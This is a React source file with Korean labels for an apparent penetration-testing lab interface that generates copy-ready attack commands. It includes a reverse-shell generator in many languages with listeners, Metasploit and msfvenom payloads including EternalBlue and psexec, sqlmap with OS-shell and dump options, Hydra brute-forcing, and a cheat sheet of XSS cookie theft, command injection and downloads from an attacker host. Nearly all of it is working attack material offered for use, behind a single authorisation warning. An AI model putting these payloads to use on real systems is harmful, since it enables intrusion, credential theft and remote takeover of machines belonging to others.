import { useEffect, useMemo, useState } from "react";
import { useToast } from "@/hooks/use-toast";
import {
  Copy, Check, AlertTriangle, Search, Globe, Database, Terminal, Shield, Zap,
  Code2, BookOpen, FileWarning, ShieldCheck, ShieldAlert, Eye, EyeOff,
} from "lucide-react";
import {
  buildXss, buildSsti, buildTraversal,
  type XssContext, type XssGoal, type XssEncoding,
  type SstiEngine, type SstiStage,
  type TravEncoding, type TravBypass,
} from "@/lib/lab-payloads";
import { SCENARIOS, CATEGORY_LABEL, RISK_LABEL, type Scenario } from "@/lib/lab-scenarios";

type LabTool =
  | "scenarios"
  | "nmap"
  | "subdomain"
  | "sqli"
  | "xss"
  | "ssti"
  | "traversal"
  | "msf"
  | "dirbrute"
  | "revshell"
  | "hydra"
  | "payloads";

const TOOL_LIST: { id: LabTool; label: string; icon: React.ReactNode; group?: string }[] = [
  { id: "scenarios", label: "시나리오 카탈로그", icon: <BookOpen className="w-4 h-4" />, group: "학습" },
  { id: "nmap", label: "Nmap 명령 빌더", icon: <Search className="w-4 h-4" />, group: "정찰" },
  { id: "subdomain", label: "서브도메인 정찰", icon: <Globe className="w-4 h-4" />, group: "정찰" },
  { id: "dirbrute", label: "디렉토리 브포 (gobuster/ffuf)", icon: <Terminal className="w-4 h-4" />, group: "정찰" },
  { id: "sqli", label: "SQLi (sqlmap)", icon: <Database className="w-4 h-4" />, group: "웹" },
  { id: "xss", label: "XSS 페이로드 빌더", icon: <Code2 className="w-4 h-4" />, group: "웹" },
  { id: "ssti", label: "SSTI 페이로드 빌더", icon: <Code2 className="w-4 h-4" />, group: "웹" },
  { id: "traversal", label: "Path Traversal 빌더", icon: <FileWarning className="w-4 h-4" />, group: "웹" },
  { id: "msf", label: "Metasploit 스니펫", icon: <Zap className="w-4 h-4" />, group: "익스플로잇" },
  { id: "revshell", label: "리버스 셸 생성", icon: <Terminal className="w-4 h-4" />, group: "익스플로잇" },
  { id: "hydra", label: "Hydra 무차별 대입", icon: <Shield className="w-4 h-4" />, group: "익스플로잇" },
  { id: "payloads", label: "공격 페이로드 치트시트", icon: <Shield className="w-4 h-4" />, group: "참고" },
];

// ──────────────────────────────────────────────
// Safe-mode (lab-wide) — UX guard, NOT a security control.
// Hides/masks risky payloads visually to prevent accidental copy.
// Underlying DOM still contains the strings (inspectable via DevTools).
// ──────────────────────────────────────────────
const SAFE_KEY = "zeze1.lab.safeMode";
const REVEAL_KEY = "zeze1.lab.revealRisky";

function useSafeMode() {
  const [safe, setSafe] = useState<boolean>(() => {
    try { return localStorage.getItem(SAFE_KEY) !== "0"; } catch { return true; }
  });
  const [reveal, setReveal] = useState<boolean>(() => {
    try { return localStorage.getItem(REVEAL_KEY) === "1"; } catch { return false; }
  });
  useEffect(() => { try { localStorage.setItem(SAFE_KEY, safe ? "1" : "0"); } catch {} }, [safe]);
  useEffect(() => { try { localStorage.setItem(REVEAL_KEY, reveal ? "1" : "0"); } catch {} }, [reveal]);
  return { safe, setSafe, reveal, setReveal };
}

function RiskyGate({
  risky, safe, reveal, children,
}: {
  risky: boolean; safe: boolean; reveal: boolean; children: React.ReactNode;
}) {
  if (!risky || !safe || reveal) return <>{children}</>;
  return (
    <div className="relative">
      <div className="filter blur-sm select-none pointer-events-none opacity-60">{children}</div>
      <div className="absolute inset-0 flex items-center justify-center bg-black/40 border border-amber-500/40">
        <div className="flex items-center gap-2 text-xs text-amber-400 font-bold">
          <ShieldAlert className="w-4 h-4" />
          <span>위험 페이로드 — 사이드바 [위험 표시] 토글로 공개</span>
        </div>
      </div>
    </div>
  );
}

function CopyableCmd({ cmd }: { cmd: string }) {
  const { toast } = useToast();
  const [copied, setCopied] = useState(false);
  const copy = async () => {
    await navigator.clipboard.writeText(cmd);
    setCopied(true);
    toast({ title: "복사됨" });
    setTimeout(() => setCopied(false), 1200);
  };
  return (
    <div className="relative group bg-black/60 border border-border p-3 font-mono text-xs">
      <button
        onClick={copy}
        className="absolute top-2 right-2 p-1 bg-black/80 border border-border opacity-0 group-hover:opacity-100 transition-opacity text-muted-foreground hover:text-primary"
      >
        {copied ? <Check className="w-3 h-3 text-emerald-400" /> : <Copy className="w-3 h-3" />}
      </button>
      <pre className="overflow-x-auto whitespace-pre-wrap break-all text-primary/90">{cmd}</pre>
    </div>
  );
}

function Field({ label, children }: { label: string; children: React.ReactNode }) {
  return (
    <label className="block">
      <span className="text-xs text-muted-foreground uppercase tracking-wider">{label}</span>
      <div className="mt-1">{children}</div>
    </label>
  );
}

const inputCls =
  "w-full bg-black/40 border border-border px-3 py-2 text-sm font-mono focus:outline-none focus:border-primary";

// ──────────────────────────────────────────────
// NMAP
// ──────────────────────────────────────────────
function NmapBuilder() {
  const [target, setTarget] = useState("scanme.nmap.org");
  const [scanType, setScanType] = useState("-sS");
  const [ports, setPorts] = useState("1-1000");
  const [timing, setTiming] = useState("-T4");
  const [serviceVersion, setServiceVersion] = useState(true);
  const [osDetect, setOsDetect] = useState(false);
  const [scripts, setScripts] = useState("");
  const [aggressive, setAggressive] = useState(false);
  const [output, setOutput] = useState("");

  const flags: string[] = ["nmap"];
  if (aggressive) flags.push("-A");
  else {
    flags.push(scanType);
    if (serviceVersion) flags.push("-sV");
    if (osDetect) flags.push("-O");
  }
  if (timing) flags.push(timing);
  if (ports) flags.push(`-p ${ports}`);
  if (scripts) flags.push(`--script=${scripts}`);
  if (output) flags.push(`-oA ${output}`);
  flags.push(target || "<TARGET>");
  const cmd = flags.join(" ");

  return (
    <div className="space-y-4">
      <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
        <Field label="대상 (IP/도메인/CIDR)">
          <input className={inputCls} value={target} onChange={(e) => setTarget(e.target.value)} placeholder="10.10.10.0/24 또는 example.com" />
        </Field>
        <Field label="스캔 타입">
          <select className={inputCls} value={scanType} onChange={(e) => setScanType(e.target.value)} disabled={aggressive}>
            <option value="-sS">SYN 스텔스 (-sS, root)</option>
            <option value="-sT">TCP Connect (-sT)</option>
            <option value="-sU">UDP (-sU)</option>
            <option value="-sn">Ping 스윕 (-sn)</option>
            <option value="-sV">서비스 버전만 (-sV)</option>
            <option value="-sC">기본 스크립트 (-sC)</option>
            <option value="-Pn">호스트 디스커버리 생략 (-Pn)</option>
          </select>
        </Field>
        <Field label="포트 (-p)">
          <input className={inputCls} value={ports} onChange={(e) => setPorts(e.target.value)} placeholder="1-1000, 80,443, - (전체)" />
        </Field>
        <Field label="타이밍">
          <select className={inputCls} value={timing} onChange={(e) => setTiming(e.target.value)}>
            <option value="">기본</option>
            <option value="-T0">paranoid (-T0)</option>
            <option value="-T2">polite (-T2)</option>
            <option value="-T3">normal (-T3)</option>
            <option value="-T4">aggressive (-T4)</option>
            <option value="-T5">insane (-T5)</option>
          </select>
        </Field>
        <Field label="NSE 스크립트">
          <input className={inputCls} value={scripts} onChange={(e) => setScripts(e.target.value)} placeholder="vuln, http-enum, smb-vuln-* 등" />
        </Field>
        <Field label="결과 저장 (-oA prefix)">
          <input className={inputCls} value={output} onChange={(e) => setOutput(e.target.value)} placeholder="scan_results" />
        </Field>
      </div>

      <div className="flex flex-wrap gap-4 text-xs">
        <label className="flex items-center gap-2"><input type="checkbox" checked={serviceVersion} onChange={(e) => setServiceVersion(e.target.checked)} disabled={aggressive} /> 서비스 버전 (-sV)</label>
        <label className="flex items-center gap-2"><input type="checkbox" checked={osDetect} onChange={(e) => setOsDetect(e.target.checked)} disabled={aggressive} /> OS 탐지 (-O)</label>
        <label className="flex items-center gap-2"><input type="checkbox" checked={aggressive} onChange={(e) => setAggressive(e.target.checked)} /> Aggressive (-A) — sV+O+sC+traceroute</label>
      </div>

      <div>
        <div className="text-xs text-primary uppercase tracking-wider mb-1">생성된 명령어</div>
        <CopyableCmd cmd={cmd} />
      </div>

      <div className="text-xs text-muted-foreground space-y-1 border-t border-border pt-3">
        <div className="font-bold text-primary uppercase tracking-wider mb-1">자주 쓰는 NSE 스크립트</div>
        <div>• <code className="text-primary/80">vuln</code> — 알려진 취약점 점검</div>
        <div>• <code className="text-primary/80">http-enum,http-title,http-headers</code> — 웹 정보 수집</div>
        <div>• <code className="text-primary/80">smb-vuln-ms17-010</code> — EternalBlue 점검</div>
        <div>• <code className="text-primary/80">ssl-enum-ciphers</code> — TLS 암호화 스위트</div>
        <div>• <code className="text-primary/80">ftp-anon,ftp-vsftpd-backdoor</code> — FTP 점검</div>
      </div>
    </div>
  );
}

// ──────────────────────────────────────────────
// Subdomain (passive crt.sh + command refs)
// ──────────────────────────────────────────────
function SubdomainTool() {
  const { toast } = useToast();
  const [domain, setDomain] = useState("");
  const [loading, setLoading] = useState(false);
  const [result, setResult] = useState<{ count: number; subdomains: string[] } | null>(null);
  const [error, setError] = useState<string | null>(null);

  const run = async () => {
    if (!domain.trim()) return;
    setLoading(true);
    setError(null);
    setResult(null);
    try {
      const r = await fetch(`/api/lab/subdomains?domain=${encodeURIComponent(domain.trim())}`);
      const j = await r.json();
      if (!r.ok) {
        setError(j.error ?? "조회 실패");
      } else {
        setResult(j);
        toast({ title: `서브도메인 ${j.count}건 발견` });
      }
    } catch (e: any) {
      setError(e?.message ?? "네트워크 오류");
    } finally {
      setLoading(false);
    }
  };

  const copyAll = async () => {
    if (!result) return;
    await navigator.clipboard.writeText(result.subdomains.join("\n"));
    toast({ title: `${result.count}건 클립보드 복사됨` });
  };

  return (
    <div className="space-y-4">
      <div className="text-xs text-muted-foreground border border-border bg-black/30 p-3">
        <strong className="text-primary">패시브 정찰</strong>: Certificate Transparency (crt.sh) 로그를 사용하므로 대상 인프라에 어떤 트래픽도 발생하지 않습니다.
      </div>
      <Field label="도메인">
        <div className="flex gap-2">
          <input
            className={inputCls}
            value={domain}
            onChange={(e) => setDomain(e.target.value)}
            onKeyDown={(e) => e.key === "Enter" && run()}
            placeholder="example.com"
          />
          <button
            onClick={run}
            disabled={loading || !domain.trim()}
            className="px-4 py-2 bg-primary/20 border border-primary text-primary hover:bg-primary/30 disabled:opacity-50 text-sm font-bold uppercase tracking-wider"
          >
            {loading ? "조회중..." : "조회"}
          </button>
        </div>
      </Field>

      {error && <div className="text-sm text-red-400 border border-red-500/40 bg-red-500/10 p-2">{error}</div>}

      {result && (
        <div>
          <div className="flex items-center justify-between mb-2">
            <div className="text-xs text-primary uppercase tracking-wider">결과: {result.count}건 (crt.sh)</div>
            <button onClick={copyAll} className="text-xs px-2 py-1 border border-border hover:border-primary hover:text-primary">전체 복사</button>
          </div>
          <div className="bg-black/60 border border-border p-3 max-h-96 overflow-y-auto font-mono text-xs space-y-0.5">
            {result.subdomains.map((s) => (
              <div key={s} className="text-primary/80 hover:text-primary">{s}</div>
            ))}
          </div>
        </div>
      )}

      <div className="text-xs text-muted-foreground border-t border-border pt-3 space-y-2">
        <div className="font-bold text-primary uppercase tracking-wider">칼리에서 능동 정찰 (참고)</div>
        <CopyableCmd cmd={`# subfinder (가장 빠름)\nsubfinder -d ${domain || "example.com"} -all -recursive`} />
        <CopyableCmd cmd={`# amass (가장 광범위, 시간 소요)\namass enum -passive -d ${domain || "example.com"}`} />
        <CopyableCmd cmd={`# assetfinder + httprobe\nassetfinder ${domain || "example.com"} | httprobe`} />
        <CopyableCmd cmd={`# DNS 브포 (gobuster)\ngobuster dns -d ${domain || "example.com"} -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt`} />
      </div>
    </div>
  );
}

// ──────────────────────────────────────────────
// SQLi (sqlmap builder)
// ──────────────────────────────────────────────
function SqliBuilder() {
  const [url, setUrl] = useState("http://target.com/page.php?id=1");
  const [method, setMethod] = useState("GET");
  const [data, setData] = useState("");
  const [cookie, setCookie] = useState("");
  const [level, setLevel] = useState("1");
  const [risk, setRisk] = useState("1");
  const [dbms, setDbms] = useState("");
  const [option, setOption] = useState("--dbs");
  const [tamper, setTamper] = useState("");
  const [batch, setBatch] = useState(true);

  const flags = ["sqlmap", `-u "${url || "<URL>"}"`];
  if (method === "POST" && data) flags.push(`--data "${data}"`);
  if (cookie) flags.push(`--cookie "${cookie}"`);
  flags.push(`--level=${level}`, `--risk=${risk}`);
  if (dbms) flags.push(`--dbms=${dbms}`);
  if (tamper) flags.push(`--tamper=${tamper}`);
  if (batch) flags.push("--batch", "--random-agent");
  flags.push(option);
  const cmd = flags.join(" ");

  return (
    <div className="space-y-4">
      <div className="text-xs text-muted-foreground border border-amber-500/40 bg-amber-500/10 p-3 flex items-start gap-2">
        <AlertTriangle className="w-4 h-4 text-amber-400 mt-0.5 shrink-0" />
        <span>본인이 소유하거나 명시적 허가를 받은 시스템에만 사용하세요. 무단 테스트는 정보통신망법 위반입니다.</span>
      </div>
      <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
        <Field label="대상 URL">
          <input className={inputCls} value={url} onChange={(e) => setUrl(e.target.value)} />
        </Field>
        <Field label="메서드">
          <select className={inputCls} value={method} onChange={(e) => setMethod(e.target.value)}>
            <option>GET</option><option>POST</option>
          </select>
        </Field>
        {method === "POST" && (
          <Field label="POST 데이터">
            <input className={inputCls} value={data} onChange={(e) => setData(e.target.value)} placeholder="user=admin&pass=admin" />
          </Field>
        )}
        <Field label="쿠키">
          <input className={inputCls} value={cookie} onChange={(e) => setCookie(e.target.value)} placeholder="PHPSESSID=abc; auth=xyz" />
        </Field>
        <Field label="Level (1-5)">
          <select className={inputCls} value={level} onChange={(e) => setLevel(e.target.value)}>
            {[1,2,3,4,5].map((n) => <option key={n}>{n}</option>)}
          </select>
        </Field>
        <Field label="Risk (1-3)">
          <select className={inputCls} value={risk} onChange={(e) => setRisk(e.target.value)}>
            {[1,2,3].map((n) => <option key={n}>{n}</option>)}
          </select>
        </Field>
        <Field label="DBMS 강제 지정">
          <select className={inputCls} value={dbms} onChange={(e) => setDbms(e.target.value)}>
            <option value="">자동</option>
            <option>MySQL</option><option>PostgreSQL</option><option>MSSQL</option><option>Oracle</option><option>SQLite</option>
          </select>
        </Field>
        <Field label="액션">
          <select className={inputCls} value={option} onChange={(e) => setOption(e.target.value)}>
            <option value="--dbs">DB 목록 (--dbs)</option>
            <option value="--current-db">현재 DB (--current-db)</option>
            <option value="--tables">테이블 (--tables)</option>
            <option value="--columns">컬럼 (--columns)</option>
            <option value="--dump">데이터 덤프 (--dump)</option>
            <option value="--dump-all">전체 덤프 (--dump-all)</option>
            <option value="--os-shell">OS 셸 (--os-shell)</option>
            <option value="--passwords">패스워드 해시 (--passwords)</option>
          </select>
        </Field>
        <Field label="Tamper 스크립트">
          <input className={inputCls} value={tamper} onChange={(e) => setTamper(e.target.value)} placeholder="space2comment,between,randomcase" />
        </Field>
      </div>
      <label className="flex items-center gap-2 text-xs">
        <input type="checkbox" checked={batch} onChange={(e) => setBatch(e.target.checked)} /> --batch (자동) + --random-agent
      </label>
      <CopyableCmd cmd={cmd} />

      <div className="text-xs text-muted-foreground border-t border-border pt-3 space-y-2">
        <div className="font-bold text-primary uppercase tracking-wider">자주 쓰는 SQLi 페이로드</div>
        <CopyableCmd cmd={`' OR '1'='1' -- -\n' OR 1=1 #\nadmin' --\n' UNION SELECT NULL,NULL,NULL -- -\n' AND SLEEP(5) -- -\n1' AND extractvalue(0x0a,concat(0x0a,(SELECT version())))-- -`} />
      </div>
    </div>
  );
}

// ──────────────────────────────────────────────
// Metasploit snippets
// ──────────────────────────────────────────────
function MsfSnippets() {
  const [lhost, setLhost] = useState("10.10.14.5");
  const [lport, setLport] = useState("4444");
  const [rhost, setRhost] = useState("10.10.10.10");

  const handler = `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST ${lhost}; set LPORT ${lport}; set ExitOnSession false; run -j"`;
  const winHandler = `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST ${lhost}; set LPORT ${lport}; run -j"`;
  const eternalblue = `use exploit/windows/smb/ms17_010_eternalblue\nset RHOSTS ${rhost}\nset LHOST ${lhost}\nset LPORT ${lport}\nrun`;
  const psexec = `use exploit/windows/smb/psexec\nset RHOSTS ${rhost}\nset SMBUser <USER>\nset SMBPass <PASS>\nset PAYLOAD windows/x64/meterpreter/reverse_tcp\nset LHOST ${lhost}\nset LPORT ${lport}\nrun`;
  const venomLin = `msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -f elf -o shell.elf`;
  const venomWin = `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -f exe -o shell.exe`;
  const venomPhp = `msfvenom -p php/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -f raw -o shell.php`;
  const venomEnc = `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -e x64/xor -i 5 -f exe -o shell_enc.exe`;

  return (
    <div className="space-y-4">
      <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
        <Field label="LHOST (공격자 IP)">
          <input className={inputCls} value={lhost} onChange={(e) => setLhost(e.target.value)} />
        </Field>
        <Field label="LPORT">
          <input className={inputCls} value={lport} onChange={(e) => setLport(e.target.value)} />
        </Field>
        <Field label="RHOST (대상)">
          <input className={inputCls} value={rhost} onChange={(e) => setRhost(e.target.value)} />
        </Field>
      </div>

      <Section title="멀티 핸들러 (리스너)">
        <CopyableCmd cmd={handler} />
        <CopyableCmd cmd={winHandler} />
      </Section>

      <Section title="EternalBlue (MS17-010)">
        <CopyableCmd cmd={eternalblue} />
      </Section>

      <Section title="PsExec (자격증명 보유 시)">
        <CopyableCmd cmd={psexec} />
      </Section>

      <Section title="msfvenom 페이로드 생성">
        <CopyableCmd cmd={venomLin} />
        <CopyableCmd cmd={venomWin} />
        <CopyableCmd cmd={venomPhp} />
        <CopyableCmd cmd={venomEnc} />
      </Section>

      <Section title="자주 쓰는 보조 모듈">
        <CopyableCmd cmd={`use auxiliary/scanner/smb/smb_version\nset RHOSTS ${rhost}\nrun`} />
        <CopyableCmd cmd={`use auxiliary/scanner/ssh/ssh_login\nset RHOSTS ${rhost}\nset USER_FILE users.txt\nset PASS_FILE pass.txt\nrun`} />
      </Section>
    </div>
  );
}

function Section({ title, children }: { title: string; children: React.ReactNode }) {
  return (
    <div>
      <div className="text-xs font-bold text-primary uppercase tracking-wider mb-2">{title}</div>
      <div className="space-y-2">{children}</div>
    </div>
  );
}

// ──────────────────────────────────────────────
// Directory bruteforce
// ──────────────────────────────────────────────
function DirBruteBuilder() {
  const [url, setUrl] = useState("http://target.com");
  const [wordlist, setWordlist] = useState("/usr/share/wordlists/dirb/common.txt");
  const [exts, setExts] = useState("php,html,txt,bak");
  const [threads, setThreads] = useState("50");
  const [tool, setTool] = useState<"gobuster" | "ffuf" | "feroxbuster">("gobuster");

  let cmd = "";
  if (tool === "gobuster") {
    cmd = `gobuster dir -u ${url} -w ${wordlist} -x ${exts} -t ${threads} --no-error -k`;
  } else if (tool === "ffuf") {
    cmd = `ffuf -u ${url}/FUZZ -w ${wordlist} -e .${exts.split(",").join(",.")} -t ${threads} -mc 200,204,301,302,307,401,403`;
  } else {
    cmd = `feroxbuster -u ${url} -w ${wordlist} -x ${exts} -t ${threads} -k`;
  }

  return (
    <div className="space-y-4">
      <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
        <Field label="도구">
          <select className={inputCls} value={tool} onChange={(e) => setTool(e.target.value as any)}>
            <option value="gobuster">gobuster</option>
            <option value="ffuf">ffuf</option>
            <option value="feroxbuster">feroxbuster</option>
          </select>
        </Field>
        <Field label="대상 URL">
          <input className={inputCls} value={url} onChange={(e) => setUrl(e.target.value)} />
        </Field>
        <Field label="워드리스트">
          <select className={inputCls} value={wordlist} onChange={(e) => setWordlist(e.target.value)}>
            <option>/usr/share/wordlists/dirb/common.txt</option>
            <option>/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt</option>
            <option>/usr/share/seclists/Discovery/Web-Content/raft-large-words.txt</option>
            <option>/usr/share/seclists/Discovery/Web-Content/big.txt</option>
            <option>/usr/share/seclists/Discovery/Web-Content/common.txt</option>
          </select>
        </Field>
        <Field label="확장자">
          <input className={inputCls} value={exts} onChange={(e) => setExts(e.target.value)} />
        </Field>
        <Field label="스레드">
          <input className={inputCls} value={threads} onChange={(e) => setThreads(e.target.value)} />
        </Field>
      </div>
      <CopyableCmd cmd={cmd} />

      <div className="text-xs text-muted-foreground border-t border-border pt-3 space-y-2">
        <div className="font-bold text-primary uppercase tracking-wider">서브도메인 / VHOST 브포 (ffuf)</div>
        <CopyableCmd cmd={`ffuf -u http://target.com -H "Host: FUZZ.target.com" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -fs <BASE_SIZE>`} />
        <div className="font-bold text-primary uppercase tracking-wider mt-2">파라미터 퍼징 (arjun)</div>
        <CopyableCmd cmd={`arjun -u http://target.com/api/endpoint -m GET`} />
      </div>
    </div>
  );
}

// ──────────────────────────────────────────────
// Reverse shell generator
// ──────────────────────────────────────────────
function RevShellGen() {
  const [lhost, setLhost] = useState("10.10.14.5");
  const [lport, setLport] = useState("9001");
  const [shell, setShell] = useState<"bash" | "bash2" | "nc" | "ncm" | "python" | "python3" | "php" | "perl" | "ruby" | "powershell" | "socat">("bash");

  const ph = `${lhost} ${lport}`;
  const map: Record<string, string> = {
    bash: `bash -i >& /dev/tcp/${lhost}/${lport} 0>&1`,
    bash2: `0<&196;exec 196<>/dev/tcp/${lhost}/${lport}; sh <&196 >&196 2>&196`,
    nc: `nc -e /bin/sh ${ph}`,
    ncm: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ph} >/tmp/f`,
    python: `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${lhost}",${lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'`,
    python3: `python3 -c 'import socket,subprocess,os,pty;s=socket.socket();s.connect(("${lhost}",${lport}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'`,
    php: `php -r '$sock=fsockopen("${lhost}",${lport});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    perl: `perl -e 'use Socket;$i="${lhost}";$p=${lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
    ruby: `ruby -rsocket -e 'exit if fork;c=TCPSocket.new("${lhost}","${lport}");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`,
    powershell: `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('${lhost}',${lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
    socat: `socat TCP:${lhost}:${lport} EXEC:'bash -li',pty,stderr,setsid,sigint,sane`,
  };

  const upgrade = `# 셸 업그레이드 (대상에서 실행)\npython3 -c 'import pty;pty.spawn("/bin/bash")'\n# 그 다음 Ctrl+Z\nstty raw -echo;fg\nexport TERM=xterm-256color`;

  return (
    <div className="space-y-4">
      <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
        <Field label="LHOST (내 IP — tun0)"><input className={inputCls} value={lhost} onChange={(e) => setLhost(e.target.value)} /></Field>
        <Field label="LPORT"><input className={inputCls} value={lport} onChange={(e) => setLport(e.target.value)} /></Field>
        <Field label="셸 종류">
          <select className={inputCls} value={shell} onChange={(e) => setShell(e.target.value as any)}>
            <option value="bash">Bash (-i /dev/tcp)</option>
            <option value="bash2">Bash (FD 196)</option>
            <option value="nc">netcat (-e)</option>
            <option value="ncm">netcat (mkfifo, no -e)</option>
            <option value="python">Python 2</option>
            <option value="python3">Python 3 (PTY)</option>
            <option value="php">PHP</option>
            <option value="perl">Perl</option>
            <option value="ruby">Ruby</option>
            <option value="powershell">PowerShell</option>
            <option value="socat">socat (TTY)</option>
          </select>
        </Field>
      </div>

      <Section title="페이로드 (대상 호스트에서 실행)">
        <CopyableCmd cmd={map[shell]!} />
      </Section>

      <Section title="리스너 (내 칼리에서 실행)">
        <CopyableCmd cmd={`# rlwrap + nc (히스토리 + 화살표 키)\nrlwrap nc -lvnp ${lport}`} />
        <CopyableCmd cmd={`# socat 리스너 (TTY)\nsocat file:\`tty\`,raw,echo=0 TCP-LISTEN:${lport}`} />
        <CopyableCmd cmd={`# pwncat-cs (자동 업그레이드 + post-exploit)\npwncat-cs -lp ${lport}`} />
      </Section>

      <Section title="셸 업그레이드">
        <CopyableCmd cmd={upgrade} />
      </Section>
    </div>
  );
}

// ──────────────────────────────────────────────
// Hydra
// ──────────────────────────────────────────────
function HydraBuilder() {
  const [target, setTarget] = useState("10.10.10.10");
  const [proto, setProto] = useState("ssh");
  const [user, setUser] = useState("admin");
  const [userList, setUserList] = useState("");
  const [passList, setPassList] = useState("/usr/share/wordlists/rockyou.txt");
  const [threads, setThreads] = useState("16");
  const [extra, setExtra] = useState("");

  const userFlag = userList ? `-L ${userList}` : `-l ${user}`;
  let cmd = `hydra ${userFlag} -P ${passList} -t ${threads} ${extra} ${target} ${proto}`.trim();
  if (proto === "http-post-form") {
    cmd = `hydra ${userFlag} -P ${passList} -t ${threads} ${target} http-post-form "/login.php:user=^USER^&pass=^PASS^:F=Invalid"`;
  }

  return (
    <div className="space-y-4">
      <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
        <Field label="대상"><input className={inputCls} value={target} onChange={(e) => setTarget(e.target.value)} /></Field>
        <Field label="프로토콜">
          <select className={inputCls} value={proto} onChange={(e) => setProto(e.target.value)}>
            <option>ssh</option><option>ftp</option><option>rdp</option><option>smb</option><option>mysql</option><option>postgres</option><option>mssql</option><option>vnc</option><option>http-get</option><option>http-post-form</option>
          </select>
        </Field>
        <Field label="사용자 (단일)"><input className={inputCls} value={user} onChange={(e) => setUser(e.target.value)} disabled={!!userList} /></Field>
        <Field label="사용자 리스트 (-L)"><input className={inputCls} value={userList} onChange={(e) => setUserList(e.target.value)} placeholder="/usr/share/seclists/Usernames/top-usernames-shortlist.txt" /></Field>
        <Field label="패스워드 리스트 (-P)"><input className={inputCls} value={passList} onChange={(e) => setPassList(e.target.value)} /></Field>
        <Field label="스레드"><input className={inputCls} value={threads} onChange={(e) => setThreads(e.target.value)} /></Field>
        <Field label="추가 옵션"><input className={inputCls} value={extra} onChange={(e) => setExtra(e.target.value)} placeholder="-f -V -s 2222" /></Field>
      </div>
      <CopyableCmd cmd={cmd} />
    </div>
  );
}

// ──────────────────────────────────────────────
// Payload cheatsheet
// ──────────────────────────────────────────────
function Payloads() {
  return (
    <div className="space-y-4">
      <Section title="XSS">
        <CopyableCmd cmd={`<script>alert(1)</script>\n<img src=x onerror=alert(1)>\n<svg/onload=alert(1)>\n<iframe src="javascript:alert(1)">\n"><script>fetch('http://attacker/?c='+document.cookie)</script>`} />
      </Section>
      <Section title="SSRF">
        <CopyableCmd cmd={`http://127.0.0.1\nhttp://169.254.169.254/latest/meta-data/  (AWS)\nhttp://metadata.google.internal/computeMetadata/v1/  (GCP)\nfile:///etc/passwd\ngopher://127.0.0.1:6379/_FLUSHALL`} />
      </Section>
      <Section title="LFI / Path Traversal">
        <CopyableCmd cmd={`../../../../etc/passwd\n....//....//....//etc/passwd\n%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd\nphp://filter/convert.base64-encode/resource=index.php\nexpect://id`} />
      </Section>
      <Section title="Command Injection">
        <CopyableCmd cmd={`; id\n| id\n\` id \`\n$(id)\n%0aid\n; sleep 5\n; curl http://attacker/$(whoami)`} />
      </Section>
      <Section title="Linux PrivEsc 체크">
        <CopyableCmd cmd={`# linpeas\ncurl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh\n\n# SUID 바이너리\nfind / -perm -4000 -type f 2>/dev/null\n\n# sudo 권한\nsudo -l\n\n# 커널 익스플로잇 정보\nuname -a; cat /etc/os-release`} />
      </Section>
      <Section title="Windows PrivEsc 체크">
        <CopyableCmd cmd={`# winPEAS\niex(new-object net.webclient).downloadstring('http://attacker/winPEASany.exe')\n\n# 시스템 정보\nsysteminfo\nwhoami /priv\nwhoami /groups\n\n# 서비스/AlwaysInstallElevated\nreg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated`} />
      </Section>
      <Section title="파일 전송 (대상으로)">
        <CopyableCmd cmd={`# 공격자 측: HTTP 서버\npython3 -m http.server 8080\n\n# 대상에서 다운로드\ncurl http://10.10.14.5:8080/file -o file\nwget http://10.10.14.5:8080/file\ncertutil -urlcache -split -f http://10.10.14.5:8080/file file.exe  (Windows)\n(New-Object Net.WebClient).DownloadFile('http://10.10.14.5:8080/file','C:\\Temp\\f.exe')`} />
      </Section>
    </div>
  );
}

// ──────────────────────────────────────────────
// XSS Builder
// ──────────────────────────────────────────────
function XssBuilder({ safe, reveal }: { safe: boolean; reveal: boolean }) {
  const [context, setContext] = useState<XssContext>("html");
  const [goal, setGoal] = useState<XssGoal>("alert");
  const [encoding, setEncoding] = useState<XssEncoding>("none");
  const [collectorUrl, setCollectorUrl] = useState("");
  const [redirectUrl, setRedirectUrl] = useState("");
  const variants = useMemo(
    () => buildXss({ context, goal, encoding, collectorUrl, redirectUrl }),
